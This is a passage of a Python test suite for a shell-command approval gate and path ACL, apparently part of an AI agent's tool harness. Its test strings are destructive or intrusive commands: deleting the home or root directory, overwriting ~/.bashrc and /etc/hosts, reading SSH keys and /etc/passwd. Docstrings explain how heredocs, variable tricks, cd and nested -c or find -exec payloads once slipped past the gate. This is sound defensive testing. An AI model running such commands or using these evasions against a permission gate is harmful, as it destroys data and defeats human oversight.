        # `\` + newline is line continuation for bash; it must not split.
        patterns = self._patterns("echo hi \\\nrm -rf /tmp/x")
        self.assertEqual(len(patterns), 1)
        self.assertIn("rm -rf /tmp/x", patterns[0])

    def test_heredoc_body_is_not_parsed_as_commands(self):
        cmd = ("cat > out.c <<'EOF'\n#include <stdio.h>\n"
               "int main(void){return 0;}\nEOF")
        self.assertEqual(len(self._patterns(cmd)), 1)

    def test_heredoc_body_cannot_swallow_the_next_command(self):
        # A `<<` inside the body must not queue a bogus heredoc that eats the
        # rest of the line: that was a real bypass during development.
        cmd = "cat > out.txt <<EOF\ncout << x\nEOF\nrm -rf ~"
        self.assertEqual(len(self._patterns(cmd)), 2)
        res = m.check_shell_approval(cmd, ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_unquoted_heredoc_substitution_is_still_gated(self):
        # bash expands (and therefore executes) `$(...)` in an unquoted body.
        res = m.check_shell_approval("cat > out.txt <<EOF\n$(rm -rf ~)\nEOF",
                                     ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_quoted_heredoc_body_is_data(self):
        res = m.check_shell_approval("cat > out.txt <<'EOF'\n$(rm -rf ~)\nEOF",
                                     ctx=self.ctx)
        self.assertTrue(res["approved"], res.get("message"))

    def test_unresolvable_delimiter_fails_closed(self):
        # `$'EOF'` cannot be reproduced by this parser, so the heredoc is
        # ignored and the body is gated as commands (over-prompting beats
        # hiding the trailing `rm`).
        res = m.check_shell_approval("cat <<$'EOF'\nbody\nrm -rf ~", ctx=self.ctx)
        self.assertFalse(res["approved"])

    def test_two_heredocs_on_one_line(self):
        cmd = "cat <<-A <<B\n\tbody a\nA\nbody b\nB\nrm -rf ~"
        self.assertEqual(len(self._patterns(cmd)), 2)
        self.assertFalse(m.check_shell_approval(cmd, ctx=self.ctx)["approved"])


class TestShellRedirectTargets(unittest.TestCase):
    """Write-redirection targets are operands (C2).

    `_shell_arity_tokens` drops the operator *and its target*, so no downstream
    check ever saw them: `echo hacked > ~/.bashrc` and `echo x >> /etc/hosts`
    were `allow` (the whole line matched `echo *`) while `touch ~/.bashrc` was
    `ask`.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_target_is_not_an_argument(self):
        node = m._shell_breakdown("echo hi > out.txt")[0]
        self.assertEqual(node.tokens, ["echo", "hi"])
        self.assertEqual(node.redirect_targets, ["out.txt"])

    def test_redirect_to_dotfile_asks(self):
        res = self._scan("echo hacked > ~/.bashrc")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn(".bashrc", res["reason"])
        self.assertIn("ask", res["reason"])

    def test_redirect_to_etc_is_not_allowed(self):
        res = self._scan("echo x >> /etc/hosts")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("/etc/hosts", res["reason"])

    def test_redirect_inside_cwd_stays_allowed(self):
        self.assertIsNone(self._scan("echo x > out.txt"))

    def test_leniency_does_not_cover_an_outside_target(self):
        # The argument is in the project, the destination is not: the old
        # CWD-leniency check only looked at arguments and auto-allowed this.
        self.assertFalse(m._shell_all_operands_inside_cwd(
            m._shell_breakdown("python3 gen.py > /etc/config")))

    def test_leniency_still_covers_inside_and_discard_targets(self):
        self.assertTrue(m._shell_all_operands_inside_cwd(
            m._shell_breakdown("rm -rf build > out.txt")))
        self.assertTrue(m._shell_all_operands_inside_cwd(
            m._shell_breakdown("rm -rf build 2>/dev/null")))

    def test_dev_null_and_terminal_devices_are_ignored(self):
        for cmd in ("make -j4 2>/dev/null", "make -j4 >/dev/null 2>&1",
                    "echo hi > /dev/tty", "echo hi >&2"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd))

    def test_gate_prompts_for_a_redirect_to_a_dotfile(self):
        with patch("sys.stdin.isatty", return_value=True), \
                patch("builtins.input", return_value="n") as asked:
            res = m.check_shell_approval("echo hacked > ~/.bashrc", ctx=self.ctx)
        self.assertFalse(res["approved"])
        self.assertTrue(asked.called)

    def test_gate_denies_redirect_to_etc_without_a_tty(self):
        with patch("sys.stdin.isatty", return_value=False):
            res = m.check_shell_approval("echo x >> /etc/hosts", ctx=self.ctx)
        self.assertFalse(res["approved"])
        self.assertIn("path ACL", res["message"])

    def test_read_redirect_target_is_not_a_write_target(self):
        node = m._shell_breakdown("wc -l < input.txt")[0]
        self.assertEqual(node.redirect_targets, [])


class TestShellHomeRefExpansion(unittest.TestCase):
    """`$HOME`/`${HOME}` must grade exactly like a literal `~` (G1).

    `_shell_operand_realpath` bailed out on any `$` (env refs are not simple
    paths) and the embedded-path regex could not match the `/` after `E` — so
    `echo hacked > $HOME/.bashrc` and `cat $HOME/.bashrc` reached no rule at all
    while the `~` spelling asked. Verified against bash: both spellings write and
    read the same file (`HOME=<tmp> bash -c 'echo x > $HOME/.bashrc'`).
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_redirect_target_is_expanded(self):
        for cmd in ("echo hacked > $HOME/.bashrc",
                    "echo hacked > ${HOME}/.bashrc"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"])
                self.assertIn(".bashrc", res["reason"])

    def test_operand_is_expanded(self):
        for cmd in ("cat $HOME/.bashrc", "head ${HOME}/.ssh/id_rsa"):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self._scan(cmd), cmd)

    def test_braced_form_resolves_the_right_path(self):
        # `${HOME}` used to slip through the regex and resolve `/.bashrc`.
        self.assertEqual(m._shell_operand_realpath("${HOME}/.bashrc"),
                         os.path.realpath(os.path.expanduser("~/.bashrc")))

    def test_code_blob_is_expanded(self):
        self.assertIsNotNone(self._scan("sh -c 'cat $HOME/.bashrc'"))

    def test_home_non_dotfile_is_unchanged(self):
        # A write under $HOME is allowed today for `~`; expanding must not change
        # the grade of the same path spelled the other way.
        self.assertIsNone(self._scan("echo x > $HOME/notes.txt"))
        self.assertIsNone(self._scan("echo x > ~/notes.txt"))

    def test_longer_variable_name_is_not_rewritten(self):
        # `$HOMEDIR` is not `$HOME`: the G1 pass leaves it alone. Under M3 it
        # is an *unset* simple variable, so bash writes `/notes.txt` and the
        # scan now denies it (it used to be opaque). Pin the new behaviour.
        self.assertEqual(m._shell_expand_home_refs("$HOMEDIR/x"), "$HOMEDIR/x")
        with patch.dict(os.environ, {}, clear=False):
            os.environ.pop("HOMEDIR", None)
            res = self._scan("echo x > $HOMEDIR/notes.txt")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_quoted_home_still_asks_conservatively(self):
        # bash expands neither `~` nor `$HOME` inside quotes, so these create a
        # literal name under the CWD. The scanner strips quotes and over-prompts;
        # that is the safe direction and matches the pre-existing `~` behaviour,
        # so it is pinned rather than "fixed" silently.
        for cmd in ('echo x > "~/.bashrc"', "echo x > '$HOME/.bashrc'"):
            with self.subTest(cmd=cmd):
                self.assertIsNotNone(self._scan(cmd))


class TestShellUnsetVarExpansion(unittest.TestCase):
    """M3: an unset simple variable expands to "" like bash.

    `_shell_operand_realpath` bailed out on any `$`, so
    `echo x > $UNSET/tmp/x` was `allow` while bash expands the empty variable
    and writes `/tmp/x` — bypassing the temp-root deny. Single quotes suppress
    expansion, so a quoted spelling must stay a literal CWD name (no false
    deny). `$HOME` keeps its own G1 pass, and `$TMPDIR` is the TMPDIR step
    (a context value, not an unset variable).
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_unset_var_in_a_redirect_is_denied(self):
        for cmd in ("echo x > $UNSET/tmp/x",
                    'echo x > "$UNSET/tmp/x"',
                    "echo x > ${UNSET}/etc/hosts",
                    "echo x > $UNSET/.bashrc"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)

    def test_unset_var_in_a_read_operand_is_seen(self):
        with patch.object(m.PathAcl, "prompt", return_value=False):
            res = self._scan("cat $UNSET/etc/passwd")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_gate_denies_even_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        res = m.check_shell_approval("echo x > $UNSET/tmp/x", self.ctx)
        self.assertFalse(res["approved"])

    def test_single_quoted_unset_var_is_literal(self):
        # bash does not expand inside '...': this is a literal CWD name.
        self.assertIsNone(self._scan("echo x > '$UNSET/tmp/x'"))

    def test_escaped_dollar_is_literal(self):
        self.assertIsNone(self._scan(r"echo x > \$UNSET/tmp/x"))

    def test_defined_var_stays_opaque(self):
        # Documented limit: a path held in a defined variable is not resolved.
        with patch.dict(os.environ, {"AQ_TEST_PATH": "/etc"}, clear=False):
            self.assertIsNone(self._scan("echo x > $AQ_TEST_PATH/passwd"))

    def test_unset_var_in_a_code_blob_is_expanded(self):
        res = self._scan("python3 -c \"open('$UNSET/tmp/x','w')\"")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_unset_var_alone_is_not_a_path(self):
        self.assertEqual(m._shell_expand_unset_refs("$UNSET"), "")
        self.assertIsNone(m._shell_operand_realpath("$UNSET"))

    def test_tmpdir_is_left_to_the_tmpdir_pass(self):
        # M3 must not turn `$TMPDIR` into "" (that would resolve to `/out`
        # before the TMPDIR step sets the context value).
        self.assertEqual(m._shell_expand_unset_refs("$TMPDIR/out"),
                         "$TMPDIR/out")
        self.assertIsNone(m._shell_operand_realpath("$TMPDIR/out"))


class TestShellEffectiveCwd(unittest.TestCase):
    """H1: relative tokens resolve against the cwd the shell is actually in.

    `cd / && echo x > rel` used to resolve `rel` against the process cwd and
    allow it while bash writes `/rel`. Writes that are already graded (the
    redirection targets) are the H1 surface; operand write targets (`cp`,
    `touch`, `tee`) are H0, and a nested `-c` payload's relative paths are H3.
    Pipelines/`&` and `$(...)`/`(...)` are separate contexts: a `cd` there
    must not leak into the next node. An opaque `cd` (`$VAR`, `cd -`, a glob)
    makes the directory unknown; relative writes after it are refused.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_cd_out_then_relative_redirect_is_denied(self):
        for cmd in ("cd / && echo x > rel.txt",
                    "cd / && echo x > rel",
                    "cd .. && echo x > rel.txt",
                    "cd /var && echo x > rel.txt",
                    "cd /; echo x > rel.txt"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)

    def test_cd_out_then_cd_back_is_allowed(self):
        cmd = f"cd /; cd {shlex.quote(os.getcwd())}; echo x > rel.txt"
        self.assertIsNone(self._scan(cmd))

    def test_pipeline_and_background_cd_do_not_leak(self):
        # `cd / | echo …`, `cd / & echo …`: the echo runs in the parent cwd.
        for cmd in ("cd / | echo x > rel.txt",
                    "cd / |& echo x > rel.txt",
                    "cd / & echo x > rel.txt"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd))

    def test_subshell_cd_writes_in_its_own_context(self):
        # `(cd / && echo x > rel)` writes `/rel` inside the subshell; the
        # group's own cwd follows its cd. `(cd /); echo x > rel` does not leak.
        res = self._scan("(cd / && echo x > rel.txt)")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIsNone(self._scan("(cd /); echo x > rel.txt"))

    def test_opaque_cd_refuses_a_relative_write(self):
        for cmd in ("cd $UNSET && echo x > rel.txt",
                    "cd $(echo /) && echo x > rel.txt"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)
                self.assertIn("unresolved cd", res["reason"])

    def test_subshell_opaque_cd_does_not_taint_the_outer(self):
        for cmd in ("(cd $UNSET); echo x > rel.txt",
                    "cd $UNSET | echo x > rel.txt"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd))

    def test_pushd_popd(self):
        res = self._scan("pushd / && echo x > rel.txt")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIsNone(self._scan("pushd /; popd; echo x > rel.txt"))

    def test_failed_cd_keeps_the_project_cwd(self):
        # bash: a failed cd leaves the shell where it was, so the write is in
        # the project.
        name = "definitely-not-a-directory-aq-h1"
        self.assertFalse(os.path.exists(name))
        self.assertIsNone(self._scan(f"cd {name} && echo x > rel.txt"))

    def test_cd_into_a_project_subdir(self):
        sub = tempfile.mkdtemp(dir=os.getcwd())
        try:
            name = shlex.quote(os.path.basename(sub))
            self.assertIsNone(self._scan(f"cd {name} && echo x > rel.txt"))
            res = self._scan(f"cd {name} && echo x > ../../outside")
            self.assertIsNotNone(res)
            self.assertFalse(res["approved"])
        finally:
            os.rmdir(sub)

    def test_reads_are_unchanged(self):
        # H1 refuses relative *writes*; a read keeps the explicit-only scan.
        self.assertIsNone(self._scan("cd / && cat rel.txt"))

    def test_dev_null_stays_discardable_and_absolute_targets_are_graded(self):
        self.assertIsNone(self._scan("cd / && echo x > /dev/null"))
        res = self._scan("cd / && echo x > /etc/hosts")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_gate_denies_even_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        res = m.check_shell_approval("cd / && echo x > rel.txt", self.ctx)
        self.assertFalse(res["approved"])

    def test_effective_cwds_tracks_pipeline_groups_and_taint(self):
        project = os.path.realpath(os.getcwd())
        cases = {
            "cd / && echo x": [project, "/"],
            "cd / | echo x": [project, project],
            "(cd /); echo x": [project, project],
            "cd $UNSET && echo x": [project, None],
            "cd . && echo x": [project, project],
        }
        for cmd, expected in cases.items():
            with self.subTest(cmd=cmd):
                nodes = m._shell_breakdown(cmd)
                self.assertEqual(m._shell_effective_cwds(nodes), expected)

    def test_operand_realpath_accepts_a_cwd(self):
        # A bare operand (`git status foo`) is not a path; a write target is.
        self.assertIsNone(m._shell_operand_realpath("rel", cwd="/"))
        self.assertEqual(
            m._shell_operand_realpath("rel", cwd="/", force_path=True), "/rel")
        self.assertEqual(m._shell_operand_realpath("rel/x", cwd="/"), "/rel/x")
        self.assertEqual(m._shell_operand_realpath("../x", cwd="/tmp"), "/x")

    def test_relative_token_classifier(self):
        self.assertTrue(m._shell_token_is_relative_path("rel/x"))
        with patch.dict(os.environ, {"AQ_TEST_PATH": "/etc"}, clear=False):
            self.assertTrue(m._shell_token_is_relative_path("$AQ_TEST_PATH/x"))
        self.assertFalse(m._shell_token_is_relative_path("/abs/x"))
        self.assertFalse(m._shell_token_is_relative_path("~/x"))
        self.assertFalse(m._shell_token_is_relative_path("-f"))
        self.assertFalse(m._shell_token_is_relative_path("http://host/x"))

    def test_home_guard_is_group_scoped(self):
        self.assertTrue(m._shell_is_home_destructive(
            m._shell_breakdown("cd / && rm -rf *")))
        # A pipeline cd dies with its subshell: the rm runs in the project.
        self.assertFalse(m._shell_is_home_destructive(
            m._shell_breakdown("cd / | rm -rf *")))
        self.assertTrue(m._shell_is_home_destructive(
            m._shell_breakdown("(cd / && rm -rf *)")))
        # The subshell inherits the outer cwd `/`: this must still be caught.
        self.assertTrue(m._shell_is_home_destructive(
            m._shell_breakdown("cd /; (rm -rf *)")))
        cmd = f"cd / ; cd {shlex.quote(os.getcwd())} ; rm -rf *"
        self.assertFalse(m._shell_is_home_destructive(m._shell_breakdown(cmd)))


class TestShellTmpdir(unittest.TestCase):
    """TMPDIR is the session scratch for tool commands, the process value for `!`.

    The scanner gets it as a context value (`_shell_acl_scan(..., tmpdir=...)`),
    so `$TMPDIR/out` is the scratch (allowed) and
    `$TMPDIR/../../../etc/passwd` escapes to `/etc` and is denied. Without a
    context it stays opaque: turning it into "" would resolve to `/out`.
    """

    def setUp(self):
        self.ctx = FakeCtx()
        self.scratch = m._scratch_root()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx, tmpdir=self.scratch)

    def test_tmpdir_expands_to_the_scratch(self):
        expected = os.path.realpath(os.path.join(self.scratch, "out.bin"))
        self.assertEqual(
            m._shell_operand_realpath("$TMPDIR/out.bin", tmpdir=self.scratch),
            expected)
        self.assertEqual(
            m._shell_expand_unset_refs("$TMPDIR/out.bin", tmpdir=self.scratch),
            os.path.join(self.scratch, "out.bin"))

    def test_tmpdir_write_is_allowed(self):
        self.assertIsNone(self._scan('echo x > "$TMPDIR/out.bin"'))

    def test_tmpdir_escape_is_denied(self):
        res = self._scan('echo x > "$TMPDIR/../../../etc/passwd"')
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_cd_tmpdir_is_resolved(self):
        self.assertIsNone(self._scan("cd $TMPDIR && echo x > rel.bin"))
        res = self._scan("cd $TMPDIR && echo x > ../../../etc/x")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_hardcoded_tmp_is_still_denied(self):
        res = self._scan("echo x > /tmp/out.bin")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_without_a_context_tmpdir_stays_opaque(self):
        self.assertIsNone(
            m._shell_acl_scan('echo x > "$TMPDIR/out.bin"', self.ctx))


class TestShellWriteTargets(unittest.TestCase):
    """H0 (a): a known writer's targets are graded as writes, not operands.

    Only the table's verbs change: `cp`/`sed -i`/`tar -cf`/`gcc -o`/`find
    -delete`/`git config` get their targets graded `write` (and resolved
    against the effective cwd), while an unknown command keeps the historical
    read-only operand scan.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_table(self):
        cases = [
            (("cp", ["a", "b"]), ["b"]),
            (("cp", ["-t", "dir", "a", "b"]), ["dir"]),
            (("mv", ["a", "b"]), ["a", "b"]),
            (("touch", ["a", "b"]), ["a", "b"]),
            (("mkdir", ["-p", "d"]), ["d"]),
            (("chmod", ["-R", "755", "f"]), ["f"]),
            (("chmod", ["--reference=a", "f"]), ["f"]),
            (("sed", ["-i", "s/x/y/", "f"]), ["f"]),
            (("sed", ["s/x/y/", "f"]), []),
            (("dd", ["if=a", "of=b"]), ["b"]),
            (("tar", ["-cf", "out.tar", "."]), ["out.tar"]),
            (("tar", ["--create", "--file", "out.tar", "."]), ["out.tar"]),
            (("tar", ["-tf", "out.tar"]), []),
            (("gcc", ["-o", "out", "main.c"]), ["out"]),
            (("find", ["/var", "-delete"]), ["/var"]),
            (("find", ["/var", "-name", "*.log"]), []),
            (("git", ["config", "--global", "core.pager", "id"]),
             ["~/.gitconfig"]),
            (("git", ["config", "--get", "core.pager"]), []),
            (("curl", ["-o", "out", "https://x"]), ["out"]),
            (("wget", ["-O", "out", "https://x"]), ["out"]),
        ]
        for (head, args), expected in cases:
            with self.subTest(head=head, args=args):
                self.assertEqual(m._shell_write_targets(head, args), expected)

    def test_graded_as_writes(self):
        for cmd in ("cp f /var/x",
                    "sed -i 's/a/b/' /var/x",
                    "gcc -o /var/x main.c",
                    "tar -cf /var/x.tar .",
                    "find /var -delete",
                    "find /var -exec rm {} +",
                    "cd / && cp f rel",
                    "cd / && touch rel",
                    "cd / && sed -i 's/x/y/' rel"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)

    def test_non_regressions(self):
        for cmd in ("cp a b", "touch a", "gcc -o out main.c",
                    "tar -cf out.tar dir", "cat /var/log/x",
                    "sed 's/x/y/' file", "find . -name '*.py'"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd), cmd)

    def test_git_config_global_is_an_ask(self):
        with patch.object(m.PathAcl, "prompt", return_value=False):
            res = self._scan("git config --global core.pager id")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_gate_denies_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        res = m.check_shell_approval("cp f /var/x", self.ctx)
        self.assertFalse(res["approved"])

    def test_tmpdir_compiler_output(self):
        self.assertIsNone(m._shell_acl_scan(
            'gcc -o "$TMPDIR/a.out" main.c', self.ctx,
            tmpdir=m._scratch_root()))
        res = m._shell_acl_scan("gcc -o /tmp/a.out main.c", self.ctx)
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])

    def test_access_plan(self):
        events = m._shell_access_plan("cp a b")
        ops = {(e["op"], os.path.basename(e["real"])) for e in events}
        self.assertIn(("write", "b"), ops)
        self.assertIn(("read", "a"), ops)
        self.assertEqual(
            m._shell_access_plan("cd / && echo x > rel")[-1]["real"], "/rel")
        git = m._shell_access_plan("git config --global core.pager id")
        self.assertEqual([e["raw"] for e in git], ["~/.gitconfig"])
        sed = m._shell_access_plan("sed -i 's/x/y/' f")
        self.assertEqual({(e["op"], os.path.basename(e["real"])) for e in sed},
                         {("write", "f"), ("read", "f")})


class TestShellNestedPayloads(unittest.TestCase):
    """H3: nested payloads inherit the effective cwd and are re-gated.

    `bash -c 'cd / && echo x > rel'` was `allow`: the `-c` argument is one
    opaque token, so the relative write inside it resolved against the project
    (or not at all). The decomposition M2 already uses
    (`_shell_embedded_commands`) is now recursed with the cwd the outer node
    runs in, so a relative write inside a payload is graded like a top-level
    one, and an unresolved cwd refuses it (fail-closed). Reads keep the
    pre-existing embedded-absolute-path pass: `bash -c 'cat /etc/passwd'`
    prompts once, not twice.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_payload_cd_out_relative_write_is_denied(self):
        for cmd in (
            "bash -c 'cd / && echo x > rel'",
            "sh -c 'cd / && echo x > rel'",
            "bash -lc 'cd / && echo x > rel'",
            "sudo bash -c 'cd / && echo x > rel'",
            "env -S 'cd / && echo x > rel'",
            "python3 -c \"import os; os.system('cd / && echo x > rel')\"",
            "bash -c \"bash -c 'cd / && echo x > rel'\"",
        ):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)
                self.assertIn("/rel", res["reason"], cmd)

    def test_outer_effective_cwd_is_inherited(self):
        for cmd in ("cd / && bash -c 'echo x > rel'",
                    "cd /; bash -c 'echo x > rel'"):
            with self.subTest(cmd=cmd):
                res = self._scan(cmd)
                self.assertIsNotNone(res, cmd)
                self.assertFalse(res["approved"], cmd)
                self.assertIn("/rel", res["reason"], cmd)

    def test_unresolved_outer_cd_refuses_the_payload_write(self):
        res = self._scan("cd $UNSET && bash -c 'echo x > rel'")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("unresolved cd", res["reason"])

    def test_unresolved_payload_cd_refuses_the_write(self):
        res = self._scan("bash -c 'cd $UNSET && echo x > rel'")
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("unresolved cd", res["reason"])

    def test_payload_in_the_project_is_allowed(self):
        for cmd in ("bash -c 'echo x > rel'",
                    "bash -c 'cp a b'",
                    "bash -c 'cd / && echo x > /dev/null'",
                    "bash -c 'cd / && cat rel'"):
            with self.subTest(cmd=cmd):
                self.assertIsNone(self._scan(cmd), cmd)

    def test_payload_cd_into_a_project_subdir(self):
        sub = tempfile.mkdtemp(dir=os.getcwd())
        try:
            name = shlex.quote(os.path.basename(sub))
            self.assertIsNone(self._scan(f"bash -c 'cd {name} && echo x > rel'"))
            res = self._scan(f"bash -c 'cd {name} && echo x > ../../outside'")
            self.assertIsNotNone(res)
            self.assertFalse(res["approved"])
        finally:
            os.rmdir(sub)

    def test_embedded_read_prompts_once(self):
        calls = []

        def fake_prompt(_self, op, realpath, rule, tool="file", context=""):
            calls.append((op, realpath))
            return True

        with patch.object(m.PathAcl, "prompt", fake_prompt):
            self.assertIsNone(self._scan("bash -c 'cat /etc/passwd'"))
        self.assertEqual(calls, [("read", "/etc/passwd")])

    def test_gate_denies_with_auto_confirm(self):
        self.ctx.auto_confirm = True
        res = m.check_shell_approval("bash -c 'cd / && echo x > rel'", self.ctx)
        self.assertFalse(res["approved"])
        self.assertEqual(res["effect"], "deny")

    def test_access_plan_includes_nested_events(self):
        plan = m._shell_access_plan("bash -c 'cd / && echo x > rel'")
        self.assertIn(("write", "/rel"), {(e["op"], e["real"]) for e in plan})
        plan = m._shell_access_plan("cd $UNSET && bash -c 'echo x > rel'")
        self.assertIn(("write", None), {(e["op"], e["real"]) for e in plan})
        plan = m._shell_access_plan("find . -exec sh -c 'cd / && echo x > rel' \\;")
        self.assertIn(("write", "/rel"), {(e["op"], e["real"]) for e in plan})
        plan = m._shell_access_plan("xargs sh -c 'cd / && echo x > rel'")
        self.assertIn(("write", "/rel"), {(e["op"], e["real"]) for e in plan})


class TestShellNestedFindXargs(unittest.TestCase):
    """`find -exec` and `xargs` payloads are commands too.

    `find` and `xargs` are allow-listed, and M2 only looked at the roots of a
    `find`, so `find . -exec rm -rf ~ \\;` and `xargs rm -rf ~` were `allow`
    while the same commands spelled directly are hard-denied.
    `_shell_embedded_commands` now returns those payloads, so the bypass-immune
    home guard and the H3 ACL recursion both see them.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _res(self, command, auto=True):
        self.ctx.auto_confirm = auto
        return m.check_shell_approval(command, ctx=self.ctx)

    def _assert_nested_deny(self, command):
        res = self._res(command)
        self.assertFalse(res["approved"], command)
        self.assertEqual(res["effect"], "deny", command)
        self.assertIn("BLOCKED (rejected)", res.get("message", ""), command)
        self.assertIn("nested `-c`", res.get("message", ""), command)

    def test_find_exec_home_and_root(self):
        for cmd in ("find . -exec rm -rf ~ \\;",
                    "find . -exec rm -rf / \\;",
                    "find . -execdir rm -rf ~ \\;",
                    "find . -exec sh -c 'rm -rf ~' \\;",
                    "find . -exec bash -lc 'rm -rf $HOME' \\;",
                    # A bare `+` is a literal argument, not the batch terminator:
                    # the `~` after it must still be seen.
                    "find . -exec rm + ~ \\;"):
            with self.subTest(cmd=cmd):
                self._assert_nested_deny(cmd)

    def test_find_exec_batching_terminator(self):
        # `{}` `+` is the batched form: the payload ends there and the project
        # itself is the target, which CWD leniency allows.
        res = self._res("find . -exec rm -rf {} +")
        self.assertNotEqual(res["effect"], "deny")
        self.assertNotIn("nested `-c`", res.get("message") or "")

    def test_xargs_destructive(self):
        for cmd in ("xargs rm -rf ~",
                    "echo x | xargs sh -c 'rm -rf ~'",
                    "find . -print0 | xargs -0 rm -rf /"):
            with self.subTest(cmd=cmd):
                self._assert_nested_deny(cmd)

    def test_acl_reaches_find_exec_relative_writes(self):
        command = "find . -exec sh -c 'cd / && echo x > rel' \\;"
        res = m._shell_acl_scan(command, self.ctx)
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("/rel", res["reason"])
        # `find *` is allow-listed, so the gate reaches the ACL scan without
        # an approval prompt: the relative write is denied on the allow path.
        self.ctx.auto_confirm = False
        gate = m.check_shell_approval(command, self.ctx)
        self.assertFalse(gate["approved"])
        self.assertEqual(gate["effect"], "deny")

    def test_acl_reaches_a_find_exec_write_target(self):
        res = m._shell_acl_scan("find . -exec tee /etc/x \\;", self.ctx)
        self.assertIsNotNone(res)
        self.assertFalse(res["approved"])
        self.assertIn("/etc/x", res["reason"])

    def test_harmless_payloads_are_not_blocked(self):
        for cmd in ("find . -exec grep -l x {} \\;",
                    "find . -exec echo hi {} \\;",
                    "find . -exec sh -c 'echo \"rm -rf ~\"' \\;",
                    "xargs sh -c 'echo \"rm -rf ~\"'",
                    "echo x | xargs echo"):
            res = self._res(cmd)
            self.assertNotEqual(res["effect"], "deny", cmd)
            self.assertNotIn("nested `-c`", res.get("message") or "", cmd)


class TestShellCommonWriters(unittest.TestCase):
    """H0 extension: the allow-listed common tools get their targets graded.

    The default permission config allow-lists `git`, `tar`, `sort`, `awk`,
    `npm`, `unzip`, `gzip`, `pip`, `cargo`, `go` and `make`. Their explicit
    write targets were invisible (`git clone … /var/lib/x`, `tar -x -C …`,
    `sort -o …`, `awk -i inplace …`, `npm --prefix …`, `unzip -d …`,
    `rsync … dest`, `pip --target …`, `cargo --target-dir …`, `go build -o …`,
    `make -C …`), so the ACL allowed writes outside the project. They are now
    in the write table, resolved against the effective cwd (H1); the
    project-local forms stay allowed. Arbitrary script execution (`python
    script.py`, `node script.js`, `make` recipes) remains a documented
    host-mode limit: no static table can see what the code writes.
    """

    def setUp(self):
        self.ctx = FakeCtx()

    def _scan(self, command):
        return m._shell_acl_scan(command, self.ctx)

    def test_table(self):
        cases = [
            (("sort", ["-o", "out", "in"]), ["out"]),
            (("tar", ["-xf", "a.tar", "-C", "/var/lib/x"]), ["/var/lib/x"]),
            (("tar", ["-xPf", "a.tar"]), ["/"]),
            (("tar", ["-cf", "out.tar", "."]), ["out.tar"]),
            # GNU tar old option word (no leading dash).
            (("tar", ["xPf", "a.tar"]), ["/"]),
            (("tar", ["xCf", "/var/lib/x", "a.tar"]), ["/var/lib/x"]),
            (("tar", ["cvf", "out.tar", "."]), ["out.tar"]),
            (("tar", ["tvf", "a.tar"]), []),
            (("awk", ["-i", "inplace", "{print}", "f"]), ["f"]),
            (("perl", ["-pi", "-e", "s/x/y/", "f"]), ["f"]),
            (("patch", ["-d", "/var/lib", "-i", "f"]), ["/var/lib"]),
            (("patch", ["-p1", "-i", "f"]), ["."]),
            (("npm", ["--prefix", "/var/lib", "install"]), ["/var/lib"]),
            (("npm", ["-g", "install", "pkg"]), ["/"]),
            (("unzip", ["a.zip", "-d", "/var/lib"]), ["/var/lib"]),
            (("gzip", ["f"]), ["f"]),
            (("rsync", ["-a", "src/", "dest/"]), ["dest/"]),
            (("pip", ["install", "--target", "/var/lib", "pkg"]),
             ["/var/lib"]),
            (("cargo", ["build", "--target-dir", "/var/lib"]),
             ["/var/lib"]),
            (("cargo", ["build"]), ["target"]),
            (("go", ["build", "-o", "/var/lib/x", "."]), ["/var/lib/x"]),
